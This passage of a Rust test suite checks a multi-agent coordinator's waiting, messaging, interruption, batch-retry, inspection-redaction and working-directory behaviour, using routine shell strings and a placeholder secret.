                let wait =
                    coordinator.wait_for(worker, Duration::from_secs(1800), WaitSignals::default());
                tokio::pin!(wait);
                std::future::poll_fn(|cx| {
                    let result = std::future::Future::poll(wait.as_mut(), cx);
                    if result.is_pending() {
                        entered.notify_one();
                    }
                    result
                })
                .await
            })
        };
        let waiting = if during_wait {
            let waiting = start_wait();
            tokio::time::timeout(Duration::from_secs(3), entered.notified())
                .await
                .unwrap();
            Some(waiting)
        } else {
            None
        };
        let (report, _) = coordinator
            .persist_team_message(
                root,
                worker,
                "/root",
                "repair is ready",
                PromptDelivery::Queue,
                DeliveryMode::NextTurn,
                TeamMessageOptions::default(),
            )
            .await
            .unwrap();
        // No activity or steer is injected: durable-only reports must be found
        // by the existing five-second recheck, even for a child with no children.
        let bound = Duration::from_secs(if during_wait { 8 } else { 3 });
        let result = tokio::time::timeout(bound, waiting.unwrap_or_else(start_wait))
            .await
            .expect("queued peer reports must not burn a childless 30-minute wait")
            .unwrap()
            .unwrap();
        assert_eq!(result["reason"], "child_message");
        assert_eq!(result["total_children"], 0);
        assert_eq!(result["messages"].as_array().unwrap().len(), 1);
        assert_eq!(
            result["messages"][0]["message_id"],
            report.message_id.to_string()
        );
        assert_eq!(result["messages"][0]["text"], "repair is ready");
        assert!(
            !coordinator.is_awaiting_reply(worker),
            "a returned report clears the outstanding reply wait"
        );
        let unread = coordinator
            .unread_messages_for_session(worker)
            .await
            .unwrap();
        assert_eq!(unread.len(), 1);
        assert_eq!(
            unread[0].message_id, steer.message_id,
            "wait must not consume a new assignment"
        );
        assert_eq!(
            coordinator
                .unread_messages_for_session(root)
                .await
                .unwrap()
                .len(),
            1,
            "a child's wait must not read or acknowledge another recipient's inbox"
        );
        let repeated = coordinator
            .wait_for(worker, Duration::from_millis(100), WaitSignals::default())
            .await
            .unwrap();
        assert_eq!(
            repeated["messages"],
            json!([]),
            "the report is returned once"
        );
        let cancel = CancellationToken::new();
        cancel.cancel();
        let stopped = tokio::time::timeout(
            Duration::from_secs(3),
            coordinator.wait_for(
                worker,
                Duration::from_secs(1800),
                WaitSignals {
                    cancel: Some(cancel),
                    ..Default::default()
                },
            ),
        )
        .await
        .expect("explicit cancellation must still end a child wait promptly")
        .unwrap();
        assert_eq!(stopped["reason"], "cancelled");
        scratch.discard().await;
    }
}

#[tokio::test]
async fn wait_agent_batches_new_reports_without_acknowledging_omitted_messages() {
    let (_directory, scratch, coordinator, root, worker) = waiting_team().await;
    let text = "é".repeat(1_200);
    for _ in 0..10 {
        coordinator
            .send_message_as(worker, "/root", &text)
            .await
            .unwrap();
    }
    let pending = coordinator.unread_messages_for_session(root).await.unwrap();
    assert_eq!(pending.len(), 10);
    assert!(pending.iter().all(|message| message.report_text == text));
    let first = coordinator
        .wait_for(root, Duration::from_millis(100), WaitSignals::default())
        .await
        .unwrap();
    let messages = first["messages"].as_array().unwrap();
    assert_eq!(messages.len(), 8);
    assert_eq!(first["more_messages"], 2);
    for (message, original) in messages.iter().zip(&pending) {
        assert_eq!(message["message_id"], json!(original.message_id));
        assert_eq!(message["sender_session_id"], json!(worker));
        assert_eq!(message["text_truncated"], true);
        assert_eq!(message["text"].as_str().unwrap().chars().count(), 1_001);
    }
    let remaining = coordinator.unread_messages_for_session(root).await.unwrap();
    assert_eq!(
        remaining
            .iter()
            .map(|message| message.message_id)
            .collect::<Vec<_>>(),
        pending[8..]
            .iter()
            .map(|message| message.message_id)
            .collect::<Vec<_>>()
    );
    let second = coordinator
        .wait_for(root, Duration::from_millis(100), WaitSignals::default())
        .await
        .unwrap();
    let second_messages = second["messages"].as_array().unwrap();
    assert_eq!(second_messages.len(), 2);
    for (message, original) in second_messages.iter().zip(&remaining) {
        assert_eq!(message["message_id"], json!(original.message_id));
    }
    assert_eq!(second["agents"], json!([]));
    assert!(
        coordinator
            .unread_messages_for_session(root)
            .await
            .unwrap()
            .is_empty()
    );
    let third = coordinator
        .wait_for(root, Duration::from_millis(100), WaitSignals::default())
        .await
        .unwrap();
    assert_eq!(third["messages"], json!([]));

    // Wake text belongs to the steer, not a second directive in wait output.
    coordinator
        .send_message_as(worker, "/root", "new input")
        .await
        .unwrap();
    let wake = coordinator.take_root_inbox().await.pop().unwrap();
    let waiting = {
        let coordinator = coordinator.clone();
        tokio::spawn(async move {
            coordinator
                .wait_for(root, Duration::from_secs(5), WaitSignals::default())
                .await
        })
    };
    tokio::time::sleep(Duration::from_millis(100)).await;
    coordinator.broadcast_root_message(wake).await;
    let input = tokio::time::timeout(Duration::from_secs(2), waiting)
        .await
        .unwrap()
        .unwrap()
        .unwrap();
    assert_eq!(input["reason"], "input_pending");
    assert_eq!(input["messages"], json!([]));
    assert_eq!(
        coordinator
            .unread_messages_for_session(root)
            .await
            .unwrap()
            .len(),
        1
    );
    scratch.discard().await;
}

#[tokio::test]
async fn wait_agent_times_out_with_a_status_line_per_child_and_accepts_long_waits() {
    let (_directory, scratch, coordinator, root, _worker) = waiting_team().await;
    let started = Instant::now();
    let result = coordinator
        .wait_for(root, Duration::from_millis(400), WaitSignals::default())
        .await
        .unwrap();
    assert!(started.elapsed() >= Duration::from_millis(400));
    assert_eq!(result["reason"], "timeout");
    assert_eq!(result["agents"][0]["status"], "running");
    assert!(result["agents"][0]["quiet_s"].is_u64());

    let spec = subagent_tool_specs(CodingProvider::Codex)
        .into_iter()
        .find(|tool| tool["name"] == "wait_agent")
        .unwrap();
    let timeout = &spec["inputSchema"]["properties"]["timeout_ms"];
    assert_eq!(timeout["maximum"], 1_800_000);
    let args: WaitAgentArgs = serde_json::from_value(json!({})).unwrap();
    assert_eq!(args.timeout(), Duration::from_secs(600));
    scratch.discard().await;
}

#[tokio::test]
async fn child_cancellation_bypasses_a_full_message_queue() {
    let (_directory, scratch, coordinator, _root, worker) = waiting_team().await;
    for stop in [false, true] {
        let (commands, _received) = mpsc::channel(1);
        commands
            .try_send(HostCommand::ClearContext { session_id: worker })
            .unwrap();
        let (priority, mut controls) = mpsc::channel(1);
        let interrupt = crate::SessionInterrupt::default();
        let mut cancelled = interrupt.subscribe();
        {
            let mut table = coordinator.table.lock().await;
            let entry = table.entries.get_mut(&worker).unwrap();
            entry.commands = Some(commands);
            entry.control = Some((priority, interrupt));
        }
        tokio::time::timeout(Duration::from_secs(1), async {
            if stop {
                coordinator.stop("worker").await
            } else {
                coordinator.interrupt("worker").await
            }
        })
        .await
        .expect("cancellation must not wait for ordinary messages")
        .unwrap();
        assert!(
            cancelled.has_changed().unwrap(),
            "turn abort signal was not sent"
        );
        cancelled.borrow_and_update();
        let command = controls.recv().await.unwrap();
        assert!(if stop {
            matches!(command, HostCommand::Stop { .. })
        } else {
            matches!(command, HostCommand::Interrupt { .. })
        });
    }
    scratch.discard().await;
}

#[tokio::test]
async fn followups_reach_an_interrupted_child() {
    let (_directory, scratch, coordinator, root, worker) = waiting_team().await;
    let (commands, mut received) = mpsc::channel(8);
    coordinator
        .table
        .lock()
        .await
        .entries
        .get_mut(&worker)
        .unwrap()
        .commands = Some(commands);
    let followup = |message: &'static str| {
        let coordinator = coordinator.clone();
        async move {
            coordinator
                .call_tool_as(
                    root,
                    "followup_task",
                    json!({"target": "worker", "message": message}),
                )
                .await
                .unwrap();
        }
    };

    // A follow-up reaches the child after a UI interruption.
    coordinator.interrupt("worker").await.unwrap();
    assert!(matches!(
        received.recv().await,
        Some(HostCommand::Interrupt { .. })
    ));
    followup("keep going").await;
    assert!(matches!(
        received.recv().await,
        Some(HostCommand::TeamPrompt { .. })
    ));

    coordinator
        .call_tool_as(root, "interrupt_agent", json!({"target": "worker"}))
        .await
        .unwrap();
    assert!(matches!(
        received.recv().await,
        Some(HostCommand::Interrupt { .. })
    ));
    // The snapshot records the interrupter for the current turn.
    assert_eq!(
        coordinator
            .resolve_snapshot("worker")
            .await
            .unwrap()
            .interrupted_by,
        Some(root)
    );
    // A real child records Running ("cancelling") while it winds down.
    child_event(
        &coordinator,
        worker,
        SessionEventKind::StatusChanged {
            status: SessionStatus::Running,
            lifecycle: None,
            detail: Some("cancelling".to_string()),
        },
    )
    .await;
    // The interrupt leaves the child idle with its last narration. The parent
    // is about to act on that, so the follow-up's wait must not end on it.
    child_event(
        &coordinator,
        worker,
        SessionEventKind::Message {
            message_id: Uuid::new_v4(),
            actor: crate::EventActor::Assistant,
            text: "Running the full suite now".to_string(),
            attachments: Vec::new(),
            status: MessageStatus::Complete,
            delivery: None,
        },
    )
    .await;
    child_event(
        &coordinator,
        worker,
        SessionEventKind::StatusChanged {
            status: SessionStatus::Ready,
            lifecycle: None,
            detail: Some("Interrupted".to_string()),
        },
    )
    .await;
    assert!(matches!(
        received.recv().await,
        Some(HostCommand::ReleaseRetainedContext { .. })
    ));
    followup("resume with the smaller fix").await;
    let waited = coordinator
        .wait_for(root, Duration::from_millis(300), WaitSignals::default())
        .await
        .unwrap();
    assert_eq!(waited["changes"], json!([]), "{waited}");
    assert!(matches!(
        received.recv().await,
        Some(HostCommand::TeamPrompt { text, .. }) if text.contains("resume with the smaller fix")
    ));
    followup("one more thing").await;
    assert!(matches!(
        received.recv().await,
        Some(HostCommand::TeamPrompt { .. })
    ));
    assert!(received.try_recv().is_err());
    scratch.discard().await;
}

#[tokio::test]
async fn followup_after_a_ui_interrupt_reaches_the_child() {
    let (_directory, scratch, coordinator, root, worker) = waiting_team().await;
    let (commands, mut received) = mpsc::channel(8);
    coordinator
        .table
        .lock()
        .await
        .entries
        .get_mut(&worker)
        .unwrap()
        .commands = Some(commands);
    coordinator
        .call_tool_as(root, "interrupt_agent", json!({"target": "worker"}))
        .await
        .unwrap();
    assert!(matches!(
        received.recv().await,
        Some(HostCommand::Interrupt { .. })
    ));
    coordinator.interrupt("worker").await.unwrap();
    assert!(matches!(
        received.recv().await,
        Some(HostCommand::Interrupt { .. })
    ));
    coordinator
        .call_tool_as(
            root,
            "followup_task",
            json!({"target": "worker", "message": "keep going"}),
        )
        .await
        .unwrap();
    assert!(matches!(
        received.recv().await,
        Some(HostCommand::TeamPrompt { text, .. }) if !text.contains("the stop is lifted")
    ));
    assert!(received.try_recv().is_err());
    scratch.discard().await;
}

#[tokio::test]
async fn team_messages_can_be_triaged_and_acknowledged_in_batches() {
    let (_directory, scratch, coordinator, root, worker) = waiting_team().await;
    for text in ["first\nwith detail", "second", "third", "fourth"] {
        coordinator
            .send_message_as(worker, "/root", text)
            .await
            .unwrap();
    }
    let unread = |args: Value| {
        let coordinator = coordinator.clone();
        async move {
            coordinator
                .call_tool_as(root, "list_unread_team_messages", args)
                .await
                .unwrap()
        }
    };
    let ack = |args: Value| {
        let coordinator = coordinator.clone();
        async move {
            coordinator
                .call_tool_as(root, "acknowledge_team_message", args)
                .await
                .unwrap()
        }
    };

    let compact = unread(json!({"compact": true})).await;
    let ids = compact
        .as_array()
        .unwrap()
        .iter()
        .map(|message| message["message_id"].clone())
        .collect::<Vec<_>>();
    assert_eq!(ids.len(), 4);
    assert_eq!(compact[0]["from"], "/root/worker");
    assert_eq!(compact[0]["first_line"], "first…");
    assert!(compact[0].get("text").is_none());

    assert_eq!(ack(json!({"message_ids": [ids[0]]})).await["count"], 1);
    assert_eq!(ack(json!({"up_to": ids[2]})).await["count"], 2);
    let last = unread(json!({"ack": true})).await;
    assert_eq!(last.as_array().unwrap().len(), 1);
    assert_eq!(last[0]["message_id"], ids[3]);
    assert_eq!(unread(json!({})).await, json!([]));
    assert_eq!(ack(json!({"all": true})).await["count"], 0);
    // The one-message form keeps working, including a repeat acknowledgement.
    assert_eq!(
        ack(json!({"message_id": ids[0]})).await["acknowledged"],
        true
    );
    scratch.discard().await;
}

#[tokio::test]
async fn an_idle_child_does_not_end_waits_for_a_running_one() {
    let (_directory, scratch, coordinator, root, worker) = waiting_team().await;
    {
        let mut table = coordinator.table.lock().await;
        let idle = table.reserve("audit", &launch()).unwrap();
        let entry = table.entries.get_mut(&idle.session_id).unwrap();
        entry.snapshot.status = SubagentStatus::Ready;
        entry.snapshot.lifecycle = Some(SubagentLifecycle::Ready);
        entry.snapshot.final_text = Some("audit finished earlier".to_string());
    }
    let wait = || {
        let coordinator = coordinator.clone();
        tokio::spawn(async move {
            coordinator
                .wait_for(root, Duration::from_secs(1800), WaitSignals::default())
                .await
                .unwrap()
        })
    };
    // Shown once, because this parent has not seen it yet...
    let first = wait().await.unwrap();
    assert_eq!(first["changes"][0]["task_name"], "/root/audit");
    // ...and then never again: the parent live-reported three identical
    // immediate returns here before the fix.
    let waiting = wait();
    tokio::time::sleep(Duration::from_millis(500)).await;
    assert!(
        !waiting.is_finished(),
        "an idle child must not end the wait"
    );
    child_event(
        &coordinator,
        worker,
        SessionEventKind::StatusChanged {
            status: SessionStatus::Failed,
            lifecycle: None,
            detail: Some("tests failed".to_string()),
        },
    )
    .await;
    let result = tokio::time::timeout(Duration::from_secs(5), waiting)
        .await
        .expect("the running child's change ends the wait")
        .unwrap();
    let changes = result["changes"].as_array().unwrap();
    assert_eq!(changes.len(), 1);
    assert_eq!(changes[0]["task_name"], "/root/worker");
    assert_eq!(changes[0]["status"], "failed");
    scratch.discard().await;
}

#[test]
fn only_a_blind_sleep_earns_the_wait_agent_hint() {
    assert_eq!(bare_sleep_seconds("sleep 300; echo waited"), Some(300));
    assert_eq!(bare_sleep_seconds("  sleep 5m && echo done"), Some(300));
    assert_eq!(bare_sleep_seconds("sleep 240"), Some(240));
    assert_eq!(bare_sleep_seconds("sleep 300 && cargo test"), None);
    assert_eq!(bare_sleep_seconds("sleep 60; echo x; rm -rf build"), None);
    assert_eq!(bare_sleep_seconds("make && sleep 300"), None);
}

#[tokio::test]
async fn shared_work_pages_bound_batch_items_without_sequence_cursor_gaps() {
    let workspace_id = Uuid::new_v4();
    let agent_id = Uuid::new_v4();
    let (scratch, session) = crate::session_store::postgres::testing::session_store().await;
    let store = session.workspace_store().await.unwrap().unwrap();
    store
        .ensure_execution_workspace(
            workspace_id,
            "pages",
            Uuid::new_v4(),
            "Human",
            agent_id,
            "Agent",
        )
        .await
        .unwrap();
    let initial = store
        .work_items(workspace_id, agent_id, Some(agent_id))
        .await
        .unwrap();
    let batch = store
        .update_work_plan(
            workspace_id,
            agent_id,
            agent_id,
            "three-items".into(),
            initial.revision,
            (0..3)
                .map(|index| crate::WorkPlanUpdate {
                    id: None,
                    content: format!("item {index}"),
                    status: crate::WorkStatus::Pending,
                })
                .collect(),
        )
        .await
        .unwrap();
    assert!(
        batch
            .items
            .iter()
            .all(|item| item.created_sequence == batch.items[0].created_sequence)
    );
    let tools = SharedWorkToolContext::new(store, workspace_id, agent_id);
    let mut ids = std::collections::HashSet::new();
    for offset in 0..3 {
        let page = tools
            .call(
                "list_shared_work",
                json!({"limit":1,"offset":offset,"expected_revision":batch.revision}),
            )
            .await
            .unwrap();
        assert_eq!(page["total"], 3);
        assert_eq!(page["revision"], batch.revision);
        let items = page["items"].as_array().unwrap();
        assert_eq!(items.len(), 1);
        assert!(ids.insert(items[0]["work"]["id"].as_str().unwrap().to_owned()));
        assert_eq!(
            page["next_offset"],
            if offset < 2 {
                json!(offset + 1)
            } else {
                Value::Null
            }
        );
    }
    assert_eq!(
        ids,
        batch
            .items
            .iter()
            .map(|item| item.work.id.to_string())
            .collect()
    );
    tools
        .call(
            "create_shared_work",
            json!({"title":"new item","idempotency_key":"new-page-revision"}),
        )
        .await
        .unwrap();
    assert!(
        tools
            .call(
                "list_shared_work",
                json!({"limit":1,"offset":1,"expected_revision":batch.revision})
            )
            .await
            .is_err()
    );
    scratch.discard().await;
}

// A compiler cannot protect authorization, canonical text pagination or a
// lagging delivery projection; exercise the public read-only API against PG.
#[tokio::test]
async fn team_harness_inspection_is_scoped_paginated_and_non_mutating() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let child = Uuid::new_v4();
    let grandchild = Uuid::new_v4();
    let unrelated = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    store.register_child_session(root, child).await.unwrap();
    store
        .register_child_session(child, grandchild)
        .await
        .unwrap();
    store.create_session(unrelated).await.unwrap();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        launch(),
        2,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store.clone(),
    )
    .unwrap();
    let goal = crate::SessionGoal::new("canonical unfinished assignment".into(), Some(12345));
    for kind in [
        SessionEventKind::GoalUpdated { goal: goal.clone() },
        SessionEventKind::ReasoningDelta {
            text: "PRIVATE REASONING MUST NOT CROSS".into(),
        },
        SessionEventKind::Message {
            message_id: Uuid::new_v4(),
            actor: EventActor::Assistant,
            text: format!(
                "{} FINAL FULL TAIL sk-{}",
                "actual assistant prose ".repeat(100),
                "s".repeat(25)
            ),
            attachments: Vec::new(),
            status: MessageStatus::Complete,
            delivery: None,
        },
    ] {
        store
            .append(SessionEvent::new(child, 0, kind))
            .await
            .unwrap();
    }
    store
        .append(SessionEvent::new(
            child,
            0,
            SessionEventKind::Message {
                message_id: Uuid::new_v4(),
                actor: EventActor::Tool,
                text: "PRIVATE TOOL PAYLOAD".into(),
                attachments: Vec::new(),
                status: MessageStatus::Complete,
                delivery: None,
            },
        ))
        .await
        .unwrap();
    let revision = store.state(child).await.unwrap().latest_sequence;
    // Reads reach any session in the host store, including other trees.
    for (actor, target) in [(root, unrelated), (child, root), (unrelated, child)] {
        coordinator
            .call_tool_as(actor, "inspect_agent", json!({"session_id": target}))
            .await
            .unwrap();
    }
    assert!(
        coordinator
            .call_tool_as(root, "inspect_agent", json!({"session_id": Uuid::new_v4()}))
            .await
            .is_err()
    );
    let mut cursor = 0;
    let mut messages = Vec::new();
    loop {
        let page = coordinator
            .call_tool_as(
                root,
                "inspect_agent",
                json!({"session_id": child, "after_sequence": cursor, "limit": 1}),
            )
            .await
            .unwrap();
        assert_eq!(page["canonical"]["goal"]["id"], goal.id.to_string());
        assert_eq!(page["canonical"]["goal"]["token_budget"], 12345);
        assert!(!page.to_string().contains("PRIVATE REASONING"));
        assert!(!page.to_string().contains("PRIVATE TOOL PAYLOAD"));
        assert!(!page.to_string().contains(&"s".repeat(25)));
        for event in page["events"].as_array().unwrap() {
            if event["body"]["type"] == "message" {
                messages.push(event.clone());
            }
        }
        if page["has_more"] == false {
            break;
        }
        let next = page["next_after_sequence"].as_u64().unwrap();
        assert!(next > cursor);
        cursor = next;
    }
    assert_eq!(messages.len(), 1);
    assert!(
        messages[0]["body"]["text"]
            .as_str()
            .unwrap()
            .contains("FINAL FULL TAIL")
    );
    assert!(messages[0]["event_id"].is_string());
    let first = coordinator
        .call_tool_as(
            root,
            "team_snapshot",
            json!({"limit": 1, "recent_messages": 0}),
        )
        .await
        .unwrap();
    assert_eq!(first["agents"].as_array().unwrap().len(), 1);
    assert_eq!(first["has_more"], true);
    assert_eq!(
        first["agents"][0]["execution_observation"]["status"],
        Value::Null
    );
    let second = coordinator
        .call_tool_as(
            root,
            "team_snapshot",
            json!({"limit": 1, "after": first["next_after"]}),
        )
        .await
        .unwrap();
    assert_eq!(second["has_more"], false);
    assert_ne!(
        first["agents"][0]["session_id"],
        second["agents"][0]["session_id"]
    );
    // Handoff must not make canonical members depend on a live roster cache.
    coordinator.director.send_replace(crate::TeamDirector {
        session_id: child,
        path: "/root/promoted".into(),
        epoch: 1,
    });
    for target in [root, grandchild, unrelated] {
        coordinator
            .call_tool_as(child, "inspect_agent", json!({"session_id": target}))
            .await
            .unwrap();
    }
    assert_eq!(
        store.state(child).await.unwrap().latest_sequence,
        revision,
        "inspection must not mutate journal"
    );
    scratch.discard().await;
}

// Crash-window regression: the message may already be admitted when the
// parent disappears. All-target retry must recover its ID without resending.
#[tokio::test]
async fn team_harness_batch_recovers_partial_receipts_without_duplicate_followups() {
    let directory = tempdir().unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let mut root_launch = launch();
    root_launch.cwd = directory.path().to_path_buf();
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        root_launch,
        2,
        Arc::new(crate::LocalAgentTurnExecutor::default()),
        store.clone(),
    )
    .unwrap();
    let (child, child2, mut rx) = {
        let mut table = coordinator.table.lock().await;
        let child = table.reserve("one", &launch()).unwrap().session_id;
        let child2 = table.reserve("two", &launch()).unwrap().session_id;
        let (tx, rx) = mpsc::channel(1);
        let entry = table.entries.get_mut(&child).unwrap();
        entry.snapshot.status = SubagentStatus::Running;
        entry.snapshot.lifecycle = Some(SubagentLifecycle::Running);
        entry.commands = Some(tx.clone());
        let entry = table.entries.get_mut(&child2).unwrap();
        entry.snapshot.status = SubagentStatus::Running;
        entry.snapshot.lifecycle = Some(SubagentLifecycle::Running);
        entry.commands = Some(tx);
        (child, child2, rx)
    };
    bind_test_team(directory.path(), &store, root, &[child, child2]).await;
    let request = json!({"idempotency_key": "interruption", "operations": [
        {"session_id": child, "operation": "followup_task", "message": "first"},
        {"session_id": child2, "operation": "followup_task", "message": "second"}]});
    let batch = coordinator.call_tool_as(root, "team_batch", request.clone());
    assert!(
        tokio::time::timeout(Duration::from_millis(250), batch)
            .await
            .is_err(),
        "second send must block with first still buffered"
    );
    let id = Uuid::new_v5(&root, b"team-batch:interruption");
    let partial = coordinator
        .call_tool_as(root, "get_team_operation", json!({"operation_id": id}))
        .await
        .unwrap();
    assert_eq!(partial["receipt"]["results"][0]["state"], "submitted");
    assert_eq!(partial["receipt"]["results"][1]["state"], "sending");
    let first_command = rx.recv().await.unwrap();
    assert!(
        matches!(first_command, HostCommand::TeamPrompt { session_id, .. } if session_id == child)
    );
    let replay = coordinator
        .call_tool_as(root, "team_batch", request.clone())
        .await
        .unwrap();
    assert_eq!(replay["operation_id"], id.to_string());
    assert_eq!(
        replay["receipt"]["results"][0]["message_id"],
        partial["receipt"]["results"][0]["message_id"]
    );
    assert_eq!(
        replay["receipt"]["results"][1]["state"],
        "submitted_recovered"
    );
    assert!(
        rx.try_recv().is_err(),
        "retry must not replay either followup"
    );
    let message_id = replay["receipt"]["results"][0]["message_id"]
        .as_str()
        .unwrap();
    let status_before = coordinator
        .call_tool_as(
            root,
            "get_message_status",
            json!({"message_id": message_id}),
        )
        .await
        .unwrap();
    store
        .append(SessionEvent::new(
            child,
            0,
            SessionEventKind::Message {
                message_id: Uuid::parse_str(message_id).unwrap(),
                actor: EventActor::System,
                text: "first".into(),
                attachments: Vec::new(),
                status: MessageStatus::Complete,
                delivery: Some(PromptDelivery::Steer),
            },
        ))
        .await
        .unwrap();
    let status = coordinator
        .call_tool_as(
            root,
            "get_message_status",
            json!({"message_id": message_id}),
        )
        .await
        .unwrap();
    assert_eq!(
        status["deliveries"][0]["state"],
        status_before["deliveries"][0]["state"]
    );
    assert_eq!(
        status["deliveries"][0]["evidence"]["projection_may_lag"],
        true
    );
    assert_eq!(status["deliveries"][0]["evidence"]["read"], Value::Null);
    assert_eq!(status["deliveries"][0]["evidence"]["acted_on"], Value::Null);
    let mut changed = request.clone();
    changed["operations"][0]["message"] = json!("different");
    assert!(
        coordinator
            .call_tool_as(root, "team_batch", changed)
            .await
            .is_err()
    );
    assert!(
        coordinator
            .call_tool_as(child, "get_team_operation", json!({"operation_id": id}))
            .await
            .is_err()
    );
    let mut cancelled = request;
    cancelled["cancel"] = json!(true);
    assert_eq!(
        coordinator
            .call_tool_as(root, "team_batch", cancelled)
            .await
            .unwrap()["receipt"]["cancelled"],
        true
    );
    assert!(
        coordinator
            .call_tool_as(
                child,
                "team_batch",
                json!({"idempotency_key":"forbidden-config", "operations":[
        {"session_id":child2,"operation":"configure_agent","configuration":{"fast":true}}]})
            )
            .await
            .unwrap_err()
            .to_string()
            .contains("director")
    );
    let interrupt = json!({"idempotency_key":"interrupt-once", "operations":[{"session_id":child,"operation":"interrupt_agent"}]});
    let interrupted = coordinator
        .call_tool_as(root, "team_batch", interrupt.clone())
        .await
        .unwrap();
    assert_eq!(interrupted["progress"]["submitted"], 1);
    assert!(
        matches!(rx.recv().await.unwrap(), HostCommand::Interrupt { session_id } if session_id == child)
    );
    assert_eq!(
        coordinator
            .call_tool_as(root, "team_batch", interrupt)
            .await
            .unwrap()["operation_id"],
        interrupted["operation_id"]
    );
    assert!(
        rx.try_recv().is_err(),
        "successful control side effects must not repeat"
    );
    scratch.discard().await;
}

// Explicit worktree assignment must not rename/reuse an idle session with
// unrelated context. Exercise the launch path, not inferred Git ownership.
#[tokio::test]
async fn team_harness_explicit_directory_starts_a_new_worker_and_preserves_existing_context() {
    let directory = tempdir().unwrap();
    let worktree = directory.path().join("owned-worktree");
    std::fs::create_dir(&worktree).unwrap();
    let root = Uuid::new_v4();
    let (scratch, store) = crate::session_store::postgres::testing::session_store().await;
    let store = Arc::new(store);
    store.create_session(root).await.unwrap();
    let prompts = Arc::new(StdMutex::new(Vec::new()));
    let mut root_launch = launch();
    root_launch.cwd = directory.path().to_path_buf();
    root_launch.capabilities.multiplayer = false;
    let coordinator = SubagentCoordinator::new_with_store_and_executor(
        directory.path(),
        root,
        root_launch.clone(),
        2,
        Arc::new(RecordingPeerExecutor { prompts }),
        store.clone(),
    )
    .unwrap();
    let existing = {
        let mut table = coordinator.table.lock().await;
        let existing = table.reserve("existing", &root_launch).unwrap();
        let entry = table.entries.get_mut(&existing.session_id).unwrap();
        entry.snapshot.status = SubagentStatus::Ready;
        entry.snapshot.lifecycle = Some(SubagentLifecycle::Ready);
        entry.snapshot.final_text = Some("preserved user context".into());
        existing.session_id
    };
    let spawned = coordinator.call_tool("spawn_agent", json!({"task_name": "assigned", "message": "bounded harness task", "cwd": "owned-worktree"})).await.unwrap();
    let child = Uuid::parse_str(spawned["session_id"].as_str().unwrap()).unwrap();
    assert_ne!(child, existing);
    assert_eq!(coordinator.get(child).await.unwrap().cwd, worktree);
    let preserved = coordinator.get(existing).await.unwrap();
    assert_eq!(preserved.task_name, "/root/existing");
    assert_eq!(
        preserved.final_text.as_deref(),
        Some("preserved user context")
    );
    assert_eq!(preserved.cwd, directory.path());
    assert!(
        coordinator
            .call_tool(
                "spawn_agent",
                json!({"task_name":"invalid", "message":"task", "cwd":"/tmp"})
            )
            .await
            .is_err(),
        "manual workspace permission must deny external cwd"
    );
    coordinator.stop(&child.to_string()).await.unwrap();
    scratch.discard().await;
}

#[tokio::test]
async fn team_harness_tool_context_keeps_literal_shell_cd_separate_from_assigned_root() {
    let directory = tempdir().unwrap();
    let nested = directory.path().join("nested");
    std::fs::create_dir(&nested).unwrap();
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(directory.path()),
        CodingProvider::Codex,
        Uuid::new_v4(),
        false,
        None,
        None,
        directory.path().to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        PermissionMode::FullAccess,
    );
    dispatcher
        .call("exec", json!({"cmd":"cd nested; pwd"}))
        .await
        .unwrap();
    // Polling must preserve the public tracked-directory contract too. The
    // process launcher starts in the assigned root, before the shell's cd.
    #[cfg(unix)]
    {
        let started = dispatcher
            .call(
                "exec",
                json!({"cmd":"read -r line; pwd", "yield_time_ms":1}),
            )
            .await
            .unwrap();
        assert_eq!(started["running"], true);
        assert_eq!(started["cwd"], nested.to_string_lossy().as_ref());
        let mut finished = dispatcher
            .call(
                "exec",
                json!({"session_id":started["session_id"], "chars":"done\n", "yield_time_ms":1000}),
            )
            .await
            .unwrap();
        for _ in 0..10 {
            assert_eq!(finished["cwd"], nested.to_string_lossy().as_ref());
            if finished["running"] == false {
                break;
            }
            finished = dispatcher
                .call(
                    "exec",
                    json!({"session_id":started["session_id"], "yield_time_ms":250}),
                )
                .await
                .unwrap();
        }
        assert_eq!(finished["cwd"], nested.to_string_lossy().as_ref());
        assert_eq!(finished["running"], false);
    }
    let context = dispatcher
        .call("get_tool_context", json!({}))
        .await
        .unwrap();
    assert_eq!(
        context["default_tool_directory"],
        directory.path().to_string_lossy().as_ref()
    );
    assert_eq!(
        context["shell_directory"],
        nested.to_string_lossy().as_ref()
    );
    assert_eq!(
        dispatcher.call("exec", json!({"cmd":"pwd"})).await.unwrap()["cwd"],
        nested.to_string_lossy().as_ref()
    );
    // Retiring a scratch checkout must not strand exec: a leading absolute
    // cd recovers without silently falling back for ordinary relative commands.
    std::fs::remove_dir(&nested).unwrap();
    assert!(dispatcher.call("exec", json!({"cmd":"pwd"})).await.is_err());
    let recovered = dispatcher
        .call(
            "exec",
            json!({"cmd":format!("cd '{}' && pwd", directory.path().display())}),
        )
        .await
        .unwrap();
    assert_eq!(
        recovered["cwd"],
        directory.path().to_string_lossy().as_ref()
    );
    assert_eq!(
        dispatcher.call("exec", json!({"cmd":"pwd"})).await.unwrap()["cwd"],
        directory.path().to_string_lossy().as_ref()
    );
}

// These tests protect the actual command/socket boundary: fake runtime hosts
// cannot prove origin validation, installed SDK routing or disconnect cleanup.
#[cfg(unix)]
async fn code_client_socket_fixture(
    root: &Path,
    session_id: Uuid,
    permission: PermissionMode,
) -> (AgentToolDispatcher, AgentToolServer) {
    let dispatcher = AgentToolDispatcher::new(
        SessionGoalTools::disconnected(),
        SessionTodoTools::disconnected(),
        None,
        crate::LspService::new(root),
        CodingProvider::Codex,
        session_id,
        false,
        None,
        None,
        root.to_path_buf(),
        None,
        None,
        None,
        Vec::new(),
        None,
        crate::native_process::ProcessManager::default(),
        permission,
    );
    let server = AgentToolServer::start(root, session_id, dispatcher.clone())
        .await
        .unwrap();
    let mut environment = server.external_mcp_server().unwrap().env;
    crate::command_clients::install(root, &mut environment).unwrap();
    dispatcher.configure_command_environment(environment);
